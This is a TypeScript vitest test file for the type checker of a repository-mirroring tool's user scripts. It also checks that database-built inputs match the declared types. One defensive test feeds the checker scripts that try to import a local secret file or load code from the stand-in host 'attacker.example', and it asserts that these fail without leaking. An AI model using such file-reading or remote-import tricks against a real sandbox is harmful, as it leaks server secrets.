import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { SCRIPT_TEMPLATE } from "@amber/shared";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { buildScriptInputs } from "../src/scripts/inputs.ts";
import { MAX_DIAGNOSTICS, typecheckScript } from "../src/scripts/typecheck.ts";
import { createTempDb, seedForge, type TempDb } from "./helpers.ts";

const messages = async (code: string): Promise<string[]> =>
  (await typecheckScript(code)).map((diagnostic) => diagnostic.message);

describe("typecheckScript", () => {
  it("accepts the template a new script starts as", async () => {
    expect(await typecheckScript(SCRIPT_TEMPLATE)).toEqual([]);
  });

  it("accepts plain JavaScript with no annotations, fetch included", async () => {
    const code = `export default async function (mine, context) {
      const response = await fetch("https://example.com/list.json");
      const list = await response.json();
      console.log(mine.length, context.repos.length, new URL("https://x").host);
      return { upsert: list.map((item) => item.url) };
    }`;
    expect(await typecheckScript(code)).toEqual([]);
  });

  it("accepts a script that returns nothing", async () => {
    expect(await typecheckScript(`export default async () => { console.log("idle"); };`)).toEqual(
      [],
    );
  });

  it("accepts forkSync in every form, and reads it back from mine", async () => {
    const code = `export default (mine) => {
      const on = mine.filter((repo) => repo.forkSync?.enabled === true).length;
      console.log(on, mine[0]?.forkSync?.maxForks);
      return {
        upsert: [
          { url: "https://github.com/a/b", forkSync: true },
          { url: "https://github.com/a/c", forkSync: false },
          { url: "https://github.com/a/d", forkSync: { enabled: true, intervalMinutes: 60, maxForks: 50 } },
          { url: "https://github.com/a/e", forkSync: { maxForks: 10 } },
        ],
      };
    };`;
    expect(await typecheckScript(code)).toEqual([]);
  });

  it("refuses a forkSync of the wrong shape", async () => {
    for (const value of [`"yes"`, `{ enable: true }`, `{ maxForks: "10" }`]) {
      const code = `export default () => ({ upsert: [{ url: "https://github.com/a/b", forkSync: ${value} }] });`;
      expect((await typecheckScript(code)).length, value).toBeGreaterThan(0);
    }
  });

  it("reports a syntax error at its line and column", async () => {
    const diagnostics = await typecheckScript(`const a = 1;\nexport default ( => {`);
    expect(diagnostics.length).toBeGreaterThan(0);
    expect(diagnostics[0]).toMatchObject({ line: 2 });
    expect(diagnostics[0]!.column).toBeGreaterThan(1);
  });

  it("requires a default export that is a function", async () => {
    expect(await messages(`export const x = 1;`)).toEqual([
      "The script must export default a function.",
    ]);
    expect((await messages(`export default 5;`))[0]).toMatch(/does not match AmberScript/);
  });

  it("checks the returned shape even without annotations", async () => {
    expect((await messages(`export default () => ({ upserts: ["a"] });`))[0]).toMatch(
      /does not match AmberScript/,
    );
    expect((await messages(`export default () => ({ upsert: [5] });`))[0]).toMatch(
      /does not match AmberScript/,
    );
    expect(
      await messages(`export default () => ({ upsert: [{ url: "a", paused: true }] });`),
    ).toEqual([]);
    expect(await messages(`export default () => ({ remove: ["https://x/y", 4] });`)).toEqual([]);
  });

  it("checks how an annotated script uses its arguments", async () => {
    const code = `/** @type {AmberScript} */
export default (mine, context) => {
  console.log(context.script.idd);
  return { upsert: mine.map((repo) => repo.urll) };
};`;
    const found = await typecheckScript(code);
    expect(found.map((diagnostic) => diagnostic.line)).toEqual([3, 4]);
    expect(found[1]!.message).toMatch(/urll/);
  });

  it("refuses what the sandbox does not provide, in plain words", async () => {
    const node = await messages(
      `import fs from "node:fs";\nexport default () => { process.exit(1); };`,
    );
    expect(node.join(" ")).toMatch(/node:fs/);
    expect(node.join(" ")).toMatch(/process/);
    expect(node.join(" ")).not.toMatch(/npm i/);
    const dom = await messages(`export default () => { document.title = "x"; };`);
    expect(dom[0]).toMatch(/document/);
    expect(dom[0]).toMatch(/not available to a script/);
  });

  it("reads nothing from disk but its own libraries, whatever a script names", async () => {
    // The check runs in the server process. A declaration file outside the
    // script must not be opened, or its contents could leak into a diagnostic.
    const dir = mkdtempSync(join(tmpdir(), "amber-typecheck-"));
    try {
      const secret = join(dir, "secret.d.ts").replace(/\\/g, "/");
      writeFileSync(secret, 'export declare const leaked: "TOP-SECRET-VALUE";\n');
      writeFileSync(join(dir, "secret.json"), '{ "leaked": "TOP-SECRET-VALUE" }\n');
      const attempts = [
        `import { leaked } from ${JSON.stringify(secret.replace(/\.d\.ts$/, ""))};
/** @type {number} */ const n = leaked;
export default () => {};`,
        `/// <reference path=${JSON.stringify(secret)} />
export default () => {};`,
        `import data from ${JSON.stringify(`${dir.replace(/\\/g, "/")}/secret.json`)};
/** @type {number} */ const n = data;
export default () => {};`,
        `/** @type {import(${JSON.stringify(secret.replace(/\.d\.ts$/, ""))}).leaked} */ const v = 1;
export default () => {};`,
        `import x from "//attacker.example/share/x";
export default () => {};`,
      ];
      for (const code of attempts) {
        const found = await messages(code);
        expect(found.length, code).toBeGreaterThan(0);
        expect(found.join(" "), code).not.toContain("TOP-SECRET-VALUE");
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("caps a cascade of errors", async () => {
    const code = `${Array.from({ length: 80 }, (_, i) => `undefinedThing${String(i)}();`).join("\n")}\nexport default () => {};`;
    expect(await typecheckScript(code)).toHaveLength(MAX_DIAGNOSTICS);
  });
});

describe("the declared types and the values Amber builds", () => {
  let temp: TempDb;
  beforeEach(() => {
    temp = createTempDb();
  });
  afterEach(() => {
    temp.close();
  });

  it("agree: real inputs type check against SCRIPT_TYPES_DTS", async () => {
    const { db } = temp;
    const forgeId = seedForge(db);
    const scriptId = db.run(
      "INSERT INTO scripts (uid, name, code, created_at, updated_at) VALUES ('uid000000001', 's', 'x', 1, 1)",
    ).lastInsertRowid;
    const repoSql = `INSERT INTO repos (forge_id, path, display_name, slug, short_id, stars,
        fork_parent, fork_known, gone_at, disk_usage_bytes, last_error, script_id, owner_user_id,
        created_at, updated_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, 1, ?, ?, ?, ?, (SELECT id FROM users WHERE is_admin = 1), 1, 2)`;
    const own = db.run(
      repoSql,
      forgeId,
      "a/own",
      "own",
      "a-own-00000001",
      "00000001",
      12,
      "up/stream",
      900,
      4096,
      "nope",
      scriptId,
    ).lastInsertRowid;
    db.run(
      repoSql,
      forgeId,
      "a/other",
      "other",
      "a-other-00000002",
      "00000002",
      null,
      null,
      null,
      null,
      null,
      null,
    );
    db.run(
      `INSERT INTO sync_runs (repo_id, started_at, finished_at, outcome, error, error_kind,
         duration_ms, created_at, updated_at) VALUES (?, 5, 6, 'error', 'nope', 'not_found', 1, 1, 1)`,
      own,
    );
    db.run(
      "INSERT INTO settings (scope_type, scope_id, key, value, created_at, updated_at) VALUES ('repo', ?, 'paranoid', 'true', 1, 1)",
      own,
    );
    db.run(
      `INSERT INTO fork_syncs (repo_id, enabled, interval_minutes, max_forks, created_at, updated_at)
       VALUES (?, 1, 30, 50, 1, 1)`,
      own,
    );

    const inputs = buildScriptInputs(
      db,
      { id: scriptId, uid: "uid000000001", name: "s", intervalMinutes: 60, removeEnabled: true },
      { now: 10, dryRun: true },
    );
    expect(inputs.mine).toHaveLength(1);
    expect(inputs.context.repos).toHaveLength(2);
    expect(inputs.mine[0]).toMatchObject({
      url: "https://github.com/a/own",
      host: "github.com",
      name: "own",
      gone: true,
      stars: 12,
      forkParent: "up/stream",
      lastOutcome: "error",
      lastErrorKind: "not_found",
      lastError: "nope",
      scriptId: "uid000000001",
      overrides: { paranoid: true },
      forkSync: { enabled: true, intervalMinutes: 30, maxForks: 50 },
    });
    expect(inputs.mine[0]!.settings).toMatchObject({ paranoid: true, clone_mode: "bare" });
    expect(inputs.context.repos[1]).toMatchObject({
      scriptId: null,
      gone: false,
      lastOutcome: null,
    });
    // Nothing a script did not add carries its error text.
    expect(Object.keys(inputs.context.repos[0]!)).not.toContain("lastError");

    const code = `/** @type {AmberOwnedRepo[]} */
const mine = ${JSON.stringify(inputs.mine)};
/** @type {AmberContext} */
const context = ${JSON.stringify(inputs.context)};
export default () => { console.log(mine, context); };`;
    expect(await typecheckScript(code)).toEqual([]);
  });
});
